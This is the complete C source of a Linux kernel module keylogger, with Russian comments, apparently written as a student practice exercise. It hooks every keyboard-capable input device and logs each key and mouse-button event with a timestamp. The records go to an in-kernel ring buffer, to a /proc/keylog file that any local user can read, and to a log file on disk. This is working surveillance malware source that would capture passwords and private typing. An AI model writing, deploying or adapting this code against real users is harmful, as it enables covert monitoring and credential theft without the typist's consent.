#include <linux/module.h>       // Обязательно для всех модулей
#include <linux/kernel.h>       // Для printk()
#include <linux/init.h>         // Для макросов __init и __exit
#include <linux/input.h>        // Для работы с input subsystem
#include <linux/proc_fs.h>      // Для работы с /proc
#include <linux/uaccess.h>      // Для copy_to_user()
#include <linux/slab.h>         // Для kmalloc() и kfree()
#include <linux/spinlock.h>     // Для spinlock
#include <linux/types.h>        // Для стандартных типов
#include <linux/fs.h>           // Для работы с файловой системой
#include <linux/file.h>         // Для filp_open, kernel_write
#include <linux/err.h>          // Для IS_ERR
#include <linux/workqueue.h>    // Для рабочих очередей
#include <linux/time.h>         // Для работы со временем
#include <linux/rtc.h>          // Для преобразования времени
#include <linux/delay.h>        // Для msleep()

#define PROC_NAME "keylog"
#define DEFAULT_BUFFER_SIZE 8192  // Увеличиваем для длинных строк

// Путь к лог-файлу
#define LOGFILE_PATH "/home/alexfresh-1/практика_кейлоггер/gr11subA/Наркевич_Алексей/logs/keylogger.log"

// Глобальные переменные
static struct proc_dir_entry *proc_file;   // Файл /proc/keylog
static char *ring_buffer;                  // Кольцевой буфер для хранения событий
static size_t buffer_size = DEFAULT_BUFFER_SIZE;
static size_t head = 0;                    // Позиция записи в буфер
static size_t tail = 0;                    // Позиция чтения из буфера
static DEFINE_SPINLOCK(buffer_lock);       // Синхронизация доступа к буферу

// Указатель на открытый лог-файл
static struct file *log_file = NULL;

// Рабочая очередь для отложенной записи в файл
static struct workqueue_struct *log_workqueue;

// Структура для отложенной работы записи в файл
struct log_work {
    struct work_struct work;
    char data[256];  // Увеличиваем для временной метки и названия клавиши
    size_t len;
};

// Время запуска модуля
static struct timespec64 module_start_time;

// Флаг активности модуля
static bool module_active = false;
static DEFINE_SPINLOCK(active_lock);

// Прототипы функций
static ssize_t keylog_read(struct file *file, char __user *ubuf, size_t count, loff_t *ppos);
static void log_work_fn(struct work_struct *work);
static void log_start_message(void);
static void log_stop_message(void);
static const char* get_key_name(unsigned int code);

// Операции для /proc/keylog
static const struct proc_ops keylog_fops = {
    .proc_read = keylog_read,
};

// Таблица идентификаторов устройств (фильтрация только клавиатур)
static const struct input_device_id keylogger_ids[] = {
    {
        .flags = INPUT_DEVICE_ID_MATCH_EVBIT,
        .evbit = { BIT_MASK(EV_KEY) }, // Устройства, поддерживающие события клавиш
    },
    { }, // Завершающий элемент
};
MODULE_DEVICE_TABLE(input, keylogger_ids);

// --- Функция получения имени клавиши ---
static const char* get_key_name(unsigned int code) {
    // Таблица соответствия кодов клавиш их именам
    static struct {
        unsigned int code;
        const char *name;
    } key_names[] = {
        // Клавиши клавиатуры
        { KEY_ESC, "Esc" },
        { KEY_1, "1" },
        { KEY_2, "2" },
        { KEY_3, "3" },
        { KEY_4, "4" },
        { KEY_5, "5" },
        { KEY_6, "6" },
        { KEY_7, "7" },
        { KEY_8, "8" },
        { KEY_9, "9" },
        { KEY_0, "0" },
        { KEY_MINUS, "-" },
        { KEY_EQUAL, "=" },
        { KEY_BACKSPACE, "Backspace" },
        { KEY_TAB, "Tab" },
        { KEY_Q, "Q" },
        { KEY_W, "W" },
        { KEY_E, "E" },
        { KEY_R, "R" },
        { KEY_T, "T" },
        { KEY_Y, "Y" },
        { KEY_U, "U" },
        { KEY_I, "I" },
        { KEY_O, "O" },
        { KEY_P, "P" },
        { KEY_LEFTBRACE, "[" },
        { KEY_RIGHTBRACE, "]" },
        { KEY_ENTER, "Enter" },
        { KEY_LEFTCTRL, "LeftCtrl" },
        { KEY_A, "A" },
        { KEY_S, "S" },
        { KEY_D, "D" },
        { KEY_F, "F" },
        { KEY_G, "G" },
        { KEY_H, "H" },
        { KEY_J, "J" },
        { KEY_K, "K" },
        { KEY_L, "L" },
        { KEY_SEMICOLON, ";" },
        { KEY_APOSTROPHE, "'" },
        { KEY_GRAVE, "`" },
        { KEY_LEFTSHIFT, "LeftShift" },
        { KEY_BACKSLASH, "\\" },
        { KEY_Z, "Z" },
        { KEY_X, "X" },
        { KEY_C, "C" },
        { KEY_V, "V" },
        { KEY_B, "B" },
        { KEY_N, "N" },
        { KEY_M, "M" },
        { KEY_COMMA, "," },
        { KEY_DOT, "." },
        { KEY_SLASH, "/" },
        { KEY_RIGHTSHIFT, "RightShift" },
        { KEY_KPASTERISK, "*" },
        { KEY_LEFTALT, "LeftAlt" },
        { KEY_SPACE, "Space" },
        { KEY_CAPSLOCK, "CapsLock" },
        { KEY_F1, "F1" },
        { KEY_F2, "F2" },
        { KEY_F3, "F3" },
        { KEY_F4, "F4" },
        { KEY_F5, "F5" },
        { KEY_F6, "F6" },
        { KEY_F7, "F7" },
        { KEY_F8, "F8" },
        { KEY_F9, "F9" },
        { KEY_F10, "F10" },
        { KEY_NUMLOCK, "NumLock" },
        { KEY_SCROLLLOCK, "ScrollLock" },
        { KEY_KP7, "KP7" },
        { KEY_KP8, "KP8" },
        { KEY_KP9, "KP9" },
        { KEY_KPMINUS, "KP-" },
        { KEY_KP4, "KP4" },
        { KEY_KP5, "KP5" },
        { KEY_KP6, "KP6" },
        { KEY_KPPLUS, "KP+" },
        { KEY_KP1, "KP1" },
        { KEY_KP2, "KP2" },
        { KEY_KP3, "KP3" },
        { KEY_KP0, "KP0" },
        { KEY_KPDOT, "KP." },
        { KEY_F11, "F11" },
        { KEY_F12, "F12" },
        { KEY_KPENTER, "KPEnter" },
        { KEY_RIGHTCTRL, "RightCtrl" },
        { KEY_KPSLASH, "KP/" },
        { KEY_SYSRQ, "SysRq" },
        { KEY_RIGHTALT, "RightAlt" },
        { KEY_HOME, "Home" },
        { KEY_UP, "Up" },
        { KEY_PAGEUP, "PageUp" },
        { KEY_LEFT, "Left" },
        { KEY_RIGHT, "Right" },
        { KEY_END, "End" },
        { KEY_DOWN, "Down" },
        { KEY_PAGEDOWN, "PageDown" },
        { KEY_INSERT, "Insert" },
        { KEY_DELETE, "Delete" },
        { KEY_LEFTMETA, "LeftMeta" },
        { KEY_RIGHTMETA, "RightMeta" },
        { KEY_COMPOSE, "Compose" },
        { KEY_POWER, "Power" },
        { KEY_SLEEP, "Sleep" },
        { KEY_WAKEUP, "WakeUp" },
        { KEY_PLAYPAUSE, "PlayPause" },
        { KEY_STOPCD, "Stop" },
        { KEY_PREVIOUSSONG, "PrevTrack" },
        { KEY_NEXTSONG, "NextTrack" },
        { KEY_MUTE, "Mute" },
        { KEY_VOLUMEUP, "VolumeUp" },
        { KEY_VOLUMEDOWN, "VolumeDown" },
        { KEY_COFFEE, "Sleep" },  // Клавиша сна/гибернации
        { KEY_CALC, "Calculator" },
        { KEY_FILE, "MyComputer" },
        { KEY_WWW, "WWW" },
        { KEY_MAIL, "Mail" },
        { KEY_SEARCH, "Search" },
        { KEY_BRIGHTNESSDOWN, "BrightnessDown" },
        { KEY_BRIGHTNESSUP, "BrightnessUp" },
        { KEY_MEDIA, "Media" },
        { KEY_SWITCHVIDEOMODE, "SwitchVideo" },
        { KEY_KBDILLUMTOGGLE, "KbdBacklightToggle" },
        { KEY_KBDILLUMDOWN, "KbdBacklightDown" },
        { KEY_KBDILLUMUP, "KbdBacklightUp" },
        { KEY_F13, "F13" },
        { KEY_F14, "F14" },
        { KEY_F15, "F15" },
        { KEY_F16, "F16" },
        { KEY_F17, "F17" },
        { KEY_F18, "F18" },
        { KEY_F19, "F19" },
        { KEY_F20, "F20" },
        { KEY_F21, "F21" },
        { KEY_F22, "F22" },
        { KEY_F23, "F23" },
        { KEY_F24, "F24" },
        
        // Кнопки мыши (ваши коды)
        { BTN_LEFT, "MouseLeft" },      // 0x110 = 272
        { BTN_RIGHT, "MouseRight" },    // 0x111 = 273
        { BTN_MIDDLE, "MouseMiddle" },  // 0x112 = 274
        
        // Дополнительные кнопки мыши
        { BTN_SIDE, "MouseSide" },      // 0x113 = 275
        { BTN_EXTRA, "MouseExtra" },    // 0x114 = 276
        { BTN_FORWARD, "MouseForward" },// 0x115 = 277
        { BTN_BACK, "MouseBack" },      // 0x116 = 278
        { BTN_TASK, "MouseTask" },      // 0x117 = 279
        
        // Колесо мыши (ось, не кнопка, но на всякий случай)
        { BTN_GEAR_DOWN, "WheelDown" }, // 0x150 = 336
        { BTN_GEAR_UP, "WheelUp" },     // 0x151 = 337
        
        // Игровые/джойстик кнопки (могут быть на некоторых мышках)
        { BTN_TRIGGER, "Trigger" },
        { BTN_THUMB, "Thumb" },
        { BTN_THUMB2, "Thumb2" },
        { BTN_TOP, "Top" },
        { BTN_TOP2, "Top2" },
        { BTN_PINKIE, "Pinkie" },
        { BTN_BASE, "Base" },
        { BTN_BASE2, "Base2" },
        { BTN_BASE3, "Base3" },
        { BTN_BASE4, "Base4" },
        { BTN_BASE5, "Base5" },
        { BTN_BASE6, "Base6" },
        { BTN_DEAD, "BtnDead" },
        
        // Сенсорные жесты (для тачпадов)
        { BTN_TOUCH, "Touch" },
        { BTN_STYLUS, "Stylus" },
        { BTN_STYLUS2, "Stylus2" },
        { BTN_TOOL_FINGER, "ToolFinger" },
        { BTN_TOOL_PEN, "ToolPen" },
        { BTN_TOOL_RUBBER, "ToolRubber" },
        { BTN_TOOL_BRUSH, "ToolBrush" },
        { BTN_TOOL_PENCIL, "ToolPencil" },
        { BTN_TOOL_AIRBRUSH, "ToolAirbrush" },
        { BTN_TOOL_MOUSE, "ToolMouse" },
        { BTN_TOOL_LENS, "ToolLens" },
        { BTN_TOOL_QUINTTAP, "ToolQuintTap" },
        { BTN_TOUCH, "Touch" },
        { BTN_STYLUS, "Stylus" },
        { BTN_STYLUS2, "Stylus2" },
    };
    
    // Линейный поиск по таблице
    for (size_t i = 0; i < ARRAY_SIZE(key_names); i++) {
        if (key_names[i].code == code) {
            return key_names[i].name;
        }
    }
    
    // Если не нашли в таблице, проверяем специальные диапазоны
    if (code >= BTN_MISC && code < BTN_MOUSE) {
        // BTN_MISC (0x100) to BTN_MOUSE (0x110)
        static char misc_buf[32];
        snprintf(misc_buf, sizeof(misc_buf), "BtnMisc_%u", code - BTN_MISC);
        return misc_buf;
    } else if (code >= BTN_JOYSTICK && code < BTN_GAMEPAD) {
        // Кнопки джойстика
        static char joy_buf[32];
        snprintf(joy_buf, sizeof(joy_buf), "JoyBtn_%u", code - BTN_JOYSTICK);
        return joy_buf;
    } else if (code >= BTN_GAMEPAD && code < BTN_DIGI) {
        // Кнопки геймпада
        static char gamepad_buf[32];
        snprintf(gamepad_buf, sizeof(gamepad_buf), "Gamepad_%u", code - BTN_GAMEPAD);
        return gamepad_buf;
    } else if (code >= BTN_DIGI && code < BTN_WHEEL) {
        // Цифровые кнопки (стилусы и т.д.)
        static char digi_buf[32];
        snprintf(digi_buf, sizeof(digi_buf), "DigiBtn_%u", code - BTN_DIGI);
        return digi_buf;
    } else if (code >= BTN_WHEEL && code < BTN_TRIGGER_HAPPY) {
        // Колеса
        static char wheel_buf[32];
        snprintf(wheel_buf, sizeof(wheel_buf), "Wheel_%u", code - BTN_WHEEL);
        return wheel_buf;
    } else if (code >= BTN_TRIGGER_HAPPY && code < BTN_TRIGGER_HAPPY + 40) {
        // "Счастливые" триггеры
        static char happy_buf[32];
        snprintf(happy_buf, sizeof(happy_buf), "Happy_%u", code - BTN_TRIGGER_HAPPY);
        return happy_buf;
    }
    
    // Если не нашли в таблице и не в спец.диапазонах, формируем строку "Key_XXX"
    static char unknown_buf[32];
    snprintf(unknown_buf, sizeof(unknown_buf), "Key_%u", code);
    return unknown_buf;
}

// --- Функция записи строки в кольцевой буфер ---
// Записывает данные в кольцевой буфер с защитой от переполнения.
static void rb_write(const char *data, size_t len) {
    unsigned long flags;
    int i;

    spin_lock_irqsave(&buffer_lock, flags);

    for (i = 0; i < len; ++i) {
        ring_buffer[head] = data[i];
        head = (head + 1) % buffer_size;

        // Если буфер переполнился, двигаем tail (старые данные будут затерты)
        if (head == tail) {
            tail = (tail + 1) % buffer_size;
        }
    }

    spin_unlock_irqrestore(&buffer_lock, flags);
}

// --- Функция записи строки в лог-файл (в контексте рабочей очереди) ---
static void log_work_fn(struct work_struct *work) {
    struct log_work *lwork = container_of(work, struct log_work, work);
    loff_t pos = 0;
    
    if (log_file && lwork->len > 0) {
        kernel_write(log_file, lwork->data, lwork->len, &pos);
    }
    
    kfree(lwork);
}

// --- Функция для записи сообщения о старте/стопе ---
static void log_session_message(const char *message, struct timespec64 *ts) {
    char tmp[256];
    struct tm tm_time;
    int len;
    struct log_work *work;
    
    // Преобразуем время в читаемый формат
    time64_to_tm(ts->tv_sec, 0, &tm_time);
    
    // Формируем сообщение - используем %ld для long int
    len = snprintf(tmp, sizeof(tmp), "\n=== %s at %04ld-%02ld-%02ld %02ld:%02ld:%02ld ===\n",
                   message,
                   (long)tm_time.tm_year + 1900L, 
                   (long)tm_time.tm_mon + 1L, 
                   (long)tm_time.tm_mday,
                   (long)tm_time.tm_hour, 
                   (long)tm_time.tm_min, 
                   (long)tm_time.tm_sec);
    
    if (len <= 0)
        return;
    
    // Записываем в кольцевой буфер
    rb_write(tmp, len);
    
    // Отправляем в файл через рабочую очередь
    work = kmalloc(sizeof(*work), GFP_KERNEL);
    if (!work) {
        printk(KERN_WARNING "Keylogger: Не удалось выделить память для записи сессии\n");
        return;
    }
    
    INIT_WORK(&work->work, log_work_fn);
    memcpy(work->data, tmp, len);
    work->len = len;
    
    if (log_workqueue) {
        queue_work(log_workqueue, &work->work);
    } else {
        kfree(work);
    }
}

// --- Сообщение о старте модуля ---
static void log_start_message(void) {
    struct timespec64 ts;
    ktime_get_real_ts64(&ts);
    memcpy(&module_start_time, &ts, sizeof(ts));
    log_session_message("Keylogger STARTED", &ts);
}

// --- Сообщение о завершении модуля ---
static void log_stop_message(void) {
    struct timespec64 ts;
    ktime_get_real_ts64(&ts);
    log_session_message("Keylogger STOPPED", &ts);
}

// --- Функция обработки событий клавиатуры ---
// При каждом событии EV_KEY записываем строку с временной меткой и именем клавиши
static void keylogger_event(struct input_handle *handle, unsigned int type,
                            unsigned int code, int value) {
    unsigned long flags;
    char tmp[256];  // Увеличиваем буфер для временной метки и названия клавиши
    int len;
    struct log_work *work;
    struct timespec64 ts;
    struct tm tm_time;
    const char *key_name;

    // Обрабатываем только события клавиш (нажатие/отпускание)
    if (type != EV_KEY)
        return;

    // value: 1 - нажатие, 0 - отпускание, 2 - повтор
    if (value != 0 && value != 1 && value != 2)
        return;

    // Проверяем активен ли модуль
    spin_lock_irqsave(&active_lock, flags);
    if (!module_active) {
        spin_unlock_irqrestore(&active_lock, flags);
        return;
    }
    spin_unlock_irqrestore(&active_lock, flags);

    // Получаем текущее время
    ktime_get_real_ts64(&ts);
    
    // Преобразуем в читаемый формат (локальное время)
    time64_to_tm(ts.tv_sec, 0, &tm_time);
    
    // Получаем имя клавиши
    key_name = get_key_name(code);

    // Формируем текст записи с временной меткой и именем клавиши
    len = snprintf(tmp, sizeof(tmp), "[%04ld-%02ld-%02ld %02ld:%02ld:%02ld] Key %u (%s): %s\n",
                   (long)tm_time.tm_year + 1900L,
                   (long)tm_time.tm_mon + 1L,
                   (long)tm_time.tm_mday,
                   (long)tm_time.tm_hour,
                   (long)tm_time.tm_min,
                   (long)tm_time.tm_sec,
                   code,
                   key_name,
                   (value == 1) ? "Pressed" : (value == 0) ? "Released" : "Repeat");

    if (len <= 0)
        return;

    // Записываем в кольцевой буфер
    rb_write(tmp, len);

    // Создаем отложенную работу для записи в файл
    work = kmalloc(sizeof(*work), GFP_ATOMIC);
    if (!work) {
        printk(KERN_WARNING "Keylogger: Не удалось выделить память для отложенной записи\n");
        return;
    }
    
    INIT_WORK(&work->work, log_work_fn);
    memcpy(work->data, tmp, len);
    work->len = len;
    
    // Ставим работу в очередь
    if (log_workqueue) {
        queue_work(log_workqueue, &work->work);
    } else {
        kfree(work); // Если очередь не создана, освобождаем память
    }
}

// --- Функции подключения/отключения обработчика ---
// connect: создаёт input_handle, регистрирует его и открывает устройство
static int keylogger_connect(struct input_handler *handler, struct input_dev *dev,
                             const struct input_device_id *id) {
    struct input_handle *handle;
    int error;

    handle = kzalloc(sizeof(*handle), GFP_KERNEL);
    if (!handle)
        return -ENOMEM;

    handle->dev = dev;
    handle->handler = handler;
    handle->name = "keylogger_handle";

    error = input_register_handle(handle);
    if (error) {
        kfree(handle);
        return error;
    }

    error = input_open_device(handle);
    if (error) {
        input_unregister_handle(handle);
        kfree(handle);
        return error;
    }

    printk(KERN_INFO "Keylogger: Подключено к устройству '%s'\n", dev->name);

    return 0;
}

// disconnect: закрываем устройство, отменяем регистрацию handle и освобождаем память
static void keylogger_disconnect(struct input_handle *handle) {
    printk(KERN_INFO "Keylogger: Отключаемся от устройства '%s'\n", handle->dev->name);

    input_close_device(handle);
    input_unregister_handle(handle);
    kfree(handle);
}

// --- Операция чтения из /proc/keylog ---
// Читает данные из кольцевого буфера и копирует их в пользовательское пространство.
static ssize_t keylog_read(struct file *file, char __user *ubuf, size_t count, loff_t *ppos) {
    unsigned long flags;
    size_t len = 0, first_chunk;
    char *tmpbuf;

    // Если уже читали (смещение > 0), завершаем
    if (*ppos > 0)
        return 0;

    spin_lock_irqsave(&buffer_lock, flags);

    // Вычисляем текущую длину данных в кольцевом буфере
    if (head >= tail) {
        len = head - tail;
    } else {
        len = buffer_size - tail + head;
    }

    if (len == 0) {
        spin_unlock_irqrestore(&buffer_lock, flags);
        return 0; // Буфер пуст
    }

    if (count < len) {
        len = count; // Ограничиваем размер чтения
    }

    // Выделяем временный буфер
    tmpbuf = kmalloc(len, GFP_KERNEL);
    if (!tmpbuf) {
        spin_unlock_irqrestore(&buffer_lock, flags);
        return -ENOMEM;
    }

    // Копируем данные из кольцевого буфера
    first_chunk = min(len, buffer_size - tail);
    memcpy(tmpbuf, ring_buffer + tail, first_chunk);

    if (len > first_chunk) {
        memcpy(tmpbuf + first_chunk, ring_buffer, len - first_chunk);
    }

    tail = (tail + len) % buffer_size;

    spin_unlock_irqrestore(&buffer_lock, flags);

    // Копируем данные в пользовательское пространство
    if (copy_to_user(ubuf, tmpbuf, len)) {
        kfree(tmpbuf);
        return -EFAULT;
    }

    kfree(tmpbuf);

    *ppos = len;

    printk(KERN_INFO "Keylogger: Прочитано %zu байт из /proc\n", len);

    return len;
}

// --- Определение обработчика событий (структура) ---
static struct input_handler keylogger_handler = {
    .event = keylogger_event,
    .connect = keylogger_connect,
    .disconnect = keylogger_disconnect,
    .name = "keylogger",
    .id_table = keylogger_ids,
};

// --- Функция инициализации модуля ---
static int __init keylogger_init(void) {
    int error;

    // Устанавливаем флаг активности
    spin_lock(&active_lock);
    module_active = true;
    spin_unlock(&active_lock);

    // Выделяем память для кольцевого буфера
    ring_buffer = kmalloc(buffer_size, GFP_KERNEL);
    if (!ring_buffer) {
        printk(KERN_ERR "Keylogger: Не удалось выделить память для буфера\n");
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        return -ENOMEM;
    }
    memset(ring_buffer, 0, buffer_size);
    head = tail = 0;

    // Открываем лог  файл
    log_file = filp_open(LOGFILE_PATH, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (IS_ERR(log_file)) {
        printk(KERN_ERR "Keylogger: Не удалось открыть лог-файл '%s'\n", LOGFILE_PATH);
        log_file = NULL;
    } else {
        printk(KERN_INFO "Keylogger: Лог-файл '%s' успешно открыт\n", LOGFILE_PATH);
    }

    // Создаем рабочую очередь для записи в файл
    log_workqueue = create_singlethread_workqueue("keylogger_wq");
    if (!log_workqueue) {
        printk(KERN_ERR "Keylogger: Не удалось создать рабочую очередь\n");
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        kfree(ring_buffer);
        if (log_file) {
            filp_close(log_file, NULL);
        }
        return -ENOMEM;
    }
    printk(KERN_INFO "Keylogger: Рабочая очередь создана успешно\n");

    // Регистрируем обработчик событий
    error = input_register_handler(&keylogger_handler);
    if (error) {
        printk(KERN_ERR "Keylogger: Не удалось зарегистрировать обработчик событий (err=%d)\n", error);
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        destroy_workqueue(log_workqueue);
        kfree(ring_buffer);
        if (log_file) {
            filp_close(log_file, NULL);
        }
        return error;
    }

    // Создаём файл /proc/keylog
    proc_file = proc_create(PROC_NAME, 0444, NULL, &keylog_fops);
    if (!proc_file) {
        printk(KERN_ERR "Keylogger: Не удалось создать файл /proc/%s\n", PROC_NAME);
        spin_lock(&active_lock);
        module_active = false;
        spin_unlock(&active_lock);
        input_unregister_handler(&keylogger_handler);
        destroy_workqueue(log_workqueue);
        kfree(ring_buffer);
        if (log_file) {
            filp_close(log_file, NULL);
        }
        return -ENOMEM;
    }

    // Записываем сообщение о старте модуля
    log_start_message();
    
    printk(KERN_INFO "Keylogger: Модуль загружен успешно\n");
    return 0;
}

// --- Функция выгрузки модуля ---
static void __exit keylogger_exit(void) {
    // Устанавливаем флаг что модуль неактивен (новые события игнорируются)
    spin_lock(&active_lock);
    module_active = false;
    spin_unlock(&active_lock);
    
    // Удаляем файл /proc/keylog
    if (proc_file)
        proc_remove(proc_file);

    // Отключаем обработчик событий
    input_unregister_handler(&keylogger_handler);
    
    // Ждем немного чтобы все обработчики отключились
    msleep(50);
    
    // Ожидаем завершения всех работ в очереди
    if (log_workqueue) {
        flush_workqueue(log_workqueue);
    }
    
    // Теперь пишем сообщение о завершении работы (после всех событий)
    log_stop_message();
    
    // Ждем завершения записи STOPPED
    if (log_workqueue) {
        flush_workqueue(log_workqueue);
    }
    
    // Уничтожаем рабочую очередь
    if (log_workqueue) {
        destroy_workqueue(log_workqueue);
        printk(KERN_INFO "Keylogger: Рабочая очередь уничтожена\n");
    }

    // Освобождаем память буфера
    kfree(ring_buffer);

    // Закрываем лог-файл
    if (log_file) {
        filp_close(log_file, NULL);
        printk(KERN_INFO "Keylogger: Лог-файл закрыт\n");
    }

    printk(KERN_INFO "Keylogger: Модуль выгружен успешно\n");
}

// Регистрация функций init/exit
module_init(keylogger_init);
module_exit(keylogger_exit);

// Метаданные модуля
MODULE_LICENSE("GPL");
MODULE_AUTHOR("Наркевич Алексей");
MODULE_DESCRIPTION("Модуль keylogger с временными метками, именами клавиш и кнопок мыши, записью в файл через рабочие очереди и /proc");
MODULE_VERSION("1.7");
